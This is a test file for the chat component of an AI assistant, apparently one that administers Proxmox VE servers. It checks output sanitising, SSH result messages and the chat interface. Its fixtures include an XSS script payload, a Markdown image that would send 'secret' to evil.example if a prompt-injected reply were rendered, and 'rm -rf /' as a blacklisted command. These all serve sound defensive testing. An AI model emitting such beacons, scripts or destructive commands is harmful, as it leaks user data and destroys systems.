import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";
import {
  AiPveMarkdownContent,
  AiPveToolHistory,
  describeAiPveConfirmContinuationFailure,
  describeAiPveConfirmResult,
  initialAiPveMessages,
  isAiPveConfirmExecuted,
  isAiPveConfirmNotExecuted,
  isAiPveLogNearBottom,
  sanitizeAiPveContent,
  shouldSubmitAiPveInput,
} from "./AiPveChat";
import zh from "../../locales/zh-TW/components.json";

describe("sanitizeAiPveContent", () => {
  it("removes internal model markers from visible messages", () => {
    expect(sanitizeAiPveContent("<think>分析中</think>節點正常<|endoftext|>")).toBe("節點正常");
    expect(sanitizeAiPveContent(null)).toBe("");
  });

  it("strips only the leaked tool-call payload and keeps later content", () => {
    const out = sanitizeAiPveContent(
      '<|tool_call>call:get_nodes{"a":1}\n## 診斷結論\n正常\n```json\n{"vmid":100}\n```',
    );
    expect(out).toContain("## 診斷結論");
    expect(out).toContain('{"vmid":100}');
    expect(out).not.toContain("get_nodes");
  });

  it("strips pretty-printed nested tool-call args with braces inside strings", () => {
    const out = sanitizeAiPveContent(
      '前言\n<|tool_call>call:run{\n  "args": {"cmd": "echo }"},\n  "n": 2\n}\n結論 {x}',
    );
    expect(out).toBe("前言\n\n結論 {x}");
  });

  it("drops a truncated tool call that never closes", () => {
    expect(sanitizeAiPveContent('節點正常<|tool_call>call:get_nodes{"node":')).toBe("節點正常");
  });

  it("keeps text between two unterminated tool calls and drops both calls", () => {
    // 標記用字串相加組出來：< 與 | 之間沒有空白，和模型實際漏出的寫法一樣。
    const open = "<" + "|tool_call>";
    const input = `${open}call:get_nodes{}
結論一
${open}call:get_storage{"node":"pve1"}
結論二`;
    const out = sanitizeAiPveContent(input);
    expect(out).toBe(`結論一

結論二`);
    expect(out).not.toContain("get_nodes");
    expect(out).not.toContain("get_storage");
  });

  it("keeps both conclusions when two unterminated calls are separated by a line break", () => {
    const open = "<" + "|tool_call>";
    const out = sanitizeAiPveContent(
      `${open}call:get_nodes{}\n結論一\n${open}call:get_storage{"node":"pve1"}\n結論二`,
    );
    expect(out).toContain("結論一");
    expect(out).toContain("結論二");
    expect(out).not.toContain("get_nodes");
    expect(out).not.toContain("get_storage");
  });

  it("does not pair a lone closing marker with the next call and delete the text between them", () => {
    const open = "<" + "|tool_call>";
    const close = "<" + "tool_call|>";
    const out = sanitizeAiPveContent(
      `${open}call:get_nodes{}${close}結論一${open}call:get_storage{"node":"pve1"}${close}結論二`,
    );
    expect(out).toBe("結論一結論二");
  });

  it("removes two paired JSON tool calls and keeps the text around them", () => {
    const open = "<" + "|tool_call>";
    const close = "<" + "tool_call|>";
    const out = sanitizeAiPveContent(
      `${open}{"name":"a"}${close}中${open}{"name":"b"}${close}尾`,
    );
    expect(out).toBe("中尾");
  });

  it("removes a paired tool-call block without touching surrounding text", () => {
    expect(sanitizeAiPveContent('前言<tool_call>{"name":"get_nodes"}</tool_call>結論')).toBe("前言結論");
    expect(sanitizeAiPveContent('前言< |tool_call>{"name":"get_nodes"}< |/tool_call|>結論')).toBe("前言結論");
  });

  it("renders assistant Markdown instead of showing formatting markers", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, { content: "**CPU 使用率**\n\n- 85%" }),
    );

    expect(html).toContain("<strong>CPU 使用率</strong>");
    expect(html).toContain("<li>85%</li>");
    expect(html).not.toContain("**CPU 使用率**");
  });

  it("sanitizes raw HTML in assistant Markdown", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, {
        content: '<script>alert("xss")</script>\n\n**安全**',
      }),
    );

    expect(html).not.toContain("<script");
    expect(html).toContain("<strong>安全</strong>");
  });

  it("never renders images, so an injected reply cannot beacon data out", () => {
    const html = renderToStaticMarkup(
      React.createElement(AiPveMarkdownContent, {
        content: "診斷完成 ![x](https://evil.example/?d=secret)",
      }),
    );

    expect(html).not.toContain("<img");
    expect(html).not.toContain("evil.example");
    expect(html).toContain("診斷完成");
  });
});

describe("SSH confirmation result description", () => {
  const t = (key, options) => `${key}:${JSON.stringify(options ?? {})}`;

  it("treats only results with an exit code or output as executed", () => {
    expect(isAiPveConfirmExecuted({ exit_code: 0 })).toBe(true);
    expect(isAiPveConfirmExecuted({ exit_code: null, stdout: "load 0.1" })).toBe(true);
    expect(isAiPveConfirmExecuted({ exit_code: null })).toBe(false);
    // 後端連不上或逾時時回 exit_code -1 並帶 error：指令並沒有正常完成。
    expect(isAiPveConfirmExecuted({ exit_code: -1, error: "Unable to connect to port 22" })).toBe(false);
    expect(isAiPveConfirmNotExecuted({ exit_code: null, error: "token 無效" })).toBe(true);
    // -1 的失敗結果後端有存完成紀錄，仍要照常接續，不屬於權杖無效。
    expect(isAiPveConfirmNotExecuted({ exit_code: -1, error: "逾時" })).toBe(false);
    expect(isAiPveConfirmNotExecuted({ exit_code: null, blocked: true, block_reason: "黑名單" })).toBe(false);
  });

  it("describes executed, blocked and not-executed results differently", () => {
    expect(describeAiPveConfirmResult(
      { command: "uptime", exit_code: 0, stdout: "load 0.1" }, t, "fallback",
    )).toContain("AiPveChat.commandExecuted");
    expect(describeAiPveConfirmResult(
      { command: "rm -rf /", exit_code: null, blocked: true, block_reason: "黑名單" }, t, "fallback",
    )).toContain("AiPveChat.commandBlocked");
    expect(describeAiPveConfirmResult(
      { command: "", exit_code: null, error: "token 無效" }, t, "fallback",
    )).toContain("AiPveChat.commandNotExecuted");
  });

  it("describes a connection failure as not completed instead of executed", () => {
    const described = describeAiPveConfirmResult({
      command: "systemctl restart nginx",
      exit_code: -1,
      stdout: "",
      stderr: "",
      error: "Unable to connect to port 22 on 10.0.0.5",
      blocked: false,
    }, t, "fallback");
    expect(described).toContain("AiPveChat.commandFailed");
    expect(described).toContain("Unable to connect to port 22 on 10.0.0.5");
    expect(described).not.toContain("AiPveChat.commandExecuted");
  });

  it("puts executed output in a fenced code block so Markdown markers survive", () => {
    const described = describeAiPveConfirmResult({
      command: "df -h",
      exit_code: 0,
      stdout: "Filesystem  Size\n# note\n/dev/sda1  20G",
      stderr: "",
    }, t, "fallback");
    expect(described).toContain("```\nFilesystem  Size\n# note\n/dev/sda1  20G\n```");
  });

  it("uses a longer fence than the longest backtick run in the output", () => {
    const described = describeAiPveConfirmResult({
      command: "echo",
      exit_code: 0,
      stdout: "a ``` b",
      stderr: "",
    }, t, "fallback");
    expect(described).toContain("````\na ``` b\n````");
  });
});

describe("confirmation messages keep Markdown-special characters literal", () => {
  function zhT(key, options = {}) {
    let text = zh[key] ?? key;
    for (const [name, value] of Object.entries(options)) {
      text = text.replaceAll(`{{${name}}}`, String(value ?? ""));
    }
    return text;
  }

  function renderConfirmMessage(content) {
    return renderToStaticMarkup(React.createElement(AiPveMarkdownContent, { content }));
  }

  it("keeps <none> and __init__ in the command when rendered as Markdown", () => {
    const grepHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "docker images | grep <none>", exit_code: 0 }, zhT,
    ));
    expect(grepHtml).toContain("docker images | grep &lt;none&gt;");
    expect(grepHtml).not.toContain("<none>");

    const catHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "cat /srv/__init__.py", exit_code: 0 }, zhT,
    ));
    expect(catHtml).toContain("<code>cat /srv/__init__.py</code>");
    expect(catHtml).not.toContain("<strong>init</strong>");
  });

  it("keeps glob stars and backtick boundaries in the command literal", () => {
    const globHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "ls /a/*b* /c", exit_code: 0 }, zhT,
    ));
    expect(globHtml).toContain("<code>ls /a/*b* /c</code>");
    expect(globHtml).not.toContain("<em>b</em>");

    const backtickHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "`echo hi`", exit_code: 0 }, zhT,
    ));
    expect(backtickHtml).toContain("<code>`echo hi`</code>");

    const runHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "echo ``hi``", exit_code: 0 }, zhT,
    ));
    expect(runHtml).toContain("<code>echo ``hi``</code>");
  });

  it("puts a multiline command in a fenced block instead of joining it into the sentence", () => {
    const described = describeAiPveConfirmResult(
      { command: "ls -l\ncat /srv/__init__.py", exit_code: 0 }, zhT,
    );
    expect(described).toContain("```\nls -l\ncat /srv/__init__.py\n```");
    const html = renderConfirmMessage(described);
    expect(html).toContain("<pre>");
    expect(html).toContain("ls -l\ncat /srv/__init__.py");
    expect(html).not.toContain("<strong>init</strong>");
  });

  it("keeps blocked reasons and failure details literal in every message kind", () => {
    const blockedHtml = renderConfirmMessage(describeAiPveConfirmResult(
      {
        command: "rm -rf /",
        exit_code: null,
        blocked: true,
        block_reason: "黑名單：*重要* <none>",
      }, zhT,
    ));
    expect(blockedHtml).toContain("<code>rm -rf /</code>");
    expect(blockedHtml).toContain("黑名單：*重要* &lt;none&gt;");
    expect(blockedHtml).not.toContain("<em>重要</em>");

    const failedHtml = renderConfirmMessage(describeAiPveConfirmResult(
      {
        command: "systemctl restart nginx",
        exit_code: -1,
        error: "連線失敗：*逾時* <none>",
      }, zhT,
    ));
    expect(failedHtml).toContain("連線失敗：*逾時* &lt;none&gt;");
    expect(failedHtml).not.toContain("<em>逾時</em>");

    const continuationHtml = renderConfirmMessage(describeAiPveConfirmContinuationFailure(
      { command: "ls /a/*b* /c", exit_code: 0, stdout: "ok" }, zhT,
    ));
    expect(continuationHtml).toContain("<code>ls /a/*b* /c</code>");
    expect(continuationHtml).not.toContain("<em>b</em>");

    const notExecutedHtml = renderConfirmMessage(describeAiPveConfirmResult(
      { command: "", exit_code: null, error: "權杖無效 <none>" }, zhT,
    ));
    expect(notExecutedHtml).toContain("權杖無效 &lt;none&gt;");
  });

  it("puts a multiline failure detail in a fenced block", () => {
    const described = describeAiPveConfirmResult(
      { command: "uptime", exit_code: -1, error: "第一行 *重要*\n第二行 <none>" }, zhT,
    );
    expect(described).toContain("```\n第一行 *重要*\n第二行 <none>\n```");
    const html = renderConfirmMessage(described);
    expect(html).toContain("第一行 *重要*\n第二行 &lt;none&gt;");
    expect(html).not.toContain("<em>重要</em>");
  });
});

describe("composer keyboard behavior", () => {
  it("sends with Enter and preserves Shift+Enter for multiline drafts", () => {
    expect(shouldSubmitAiPveInput({ key: "Enter" })).toBe(true);
    expect(shouldSubmitAiPveInput({ key: "Enter", shiftKey: true })).toBe(false);
    expect(shouldSubmitAiPveInput({ key: "a" })).toBe(false);
  });

  it("does not send while confirming Chinese or Japanese composition", () => {
    expect(shouldSubmitAiPveInput({ key: "Enter" }, true)).toBe(false);
    expect(shouldSubmitAiPveInput({ key: "Enter", nativeEvent: { isComposing: true } })).toBe(false);
    // Some browsers report composition as ended on the confirming Enter.
    expect(shouldSubmitAiPveInput({ key: "Enter", nativeEvent: { keyCode: 229 } })).toBe(false);
  });

  it("ignores held Enter and modified shortcuts", () => {
    for (const modifier of ["repeat", "ctrlKey", "altKey", "metaKey"]) {
      expect(shouldSubmitAiPveInput({ key: "Enter", [modifier]: true })).toBe(false);
    }
  });
});

describe("chat reading position", () => {
  it("follows short conversations and fractional positions near the bottom", () => {
    expect(isAiPveLogNearBottom({ scrollTop: 0, scrollHeight: 200, clientHeight: 400 })).toBe(true);
    expect(isAiPveLogNearBottom({ scrollTop: 599.5, scrollHeight: 1000, clientHeight: 400 })).toBe(true);
  });

  it("stops following when the reader scrolls up into older messages", () => {
    expect(isAiPveLogNearBottom({ scrollTop: 300, scrollHeight: 1000, clientHeight: 400 })).toBe(false);
  });
});

describe("tool activity disclosure", () => {
  const t = (key, options) => (zh[key] ?? key).replace("{{count}}", String(options?.count));

  it("starts collapsed and shows readable actions and targets without raw results", () => {
    const html = renderToStaticMarkup(React.createElement(AiPveToolHistory, {
      t,
      tools: [
        { name: "get_nodes", args: { node: "pve2" } },
        { name: "ssh_exec", args: { vmid: 101, command: "private-command" }, result: { confirm_token: "private-token", error: "private-error" } },
      ],
    }));
    /* 共用 Disclosure：收合列是按鈕，預設收起（內容掛著但 inert） */
    expect(html).toMatch(/<button[^>]*aria-expanded="false"/);
    expect(html).toMatch(/<div[^>]*\binert=""/);
    expect(html).toContain("查詢紀錄（2）");
    expect(html).toContain("查詢節點狀態");
    expect(html).toContain("pve2");
    expect(html).toContain("遠端指令");
    expect(html).toContain("VMID 101");
    expect(html).not.toContain("get_nodes");
    expect(html).not.toContain("private-");
  });

  it("omits empty activity and handles new tool names without leaking them", () => {
    expect(renderToStaticMarkup(React.createElement(AiPveToolHistory, { tools: [], t }))).toBe("");
    const html = renderToStaticMarkup(React.createElement(AiPveToolHistory, { tools: [{ name: "future_internal_tool" }], t }));
    expect(html).toContain("系統查詢");
    expect(html).not.toContain("future_internal_tool");
  });
});

describe("initialAiPveMessages", () => {
  it("skips the greeting when the user already asked something", () => {
    // 首頁是先在輸入列打字才展開對話，再自我介紹一次只是白佔一格
    expect(initialAiPveMessages("節點 pve2 為什麼離線？", "我是助手")).toEqual([]);
    expect(initialAiPveMessages("  1  ", "我是助手")).toEqual([]);
  });

  it("keeps the greeting when the conversation starts empty", () => {
    expect(initialAiPveMessages("", "我是助手")).toEqual([
      { role: "assistant", content: "我是助手" },
    ]);
    expect(initialAiPveMessages(null, "我是助手")).toHaveLength(1);
  });
});
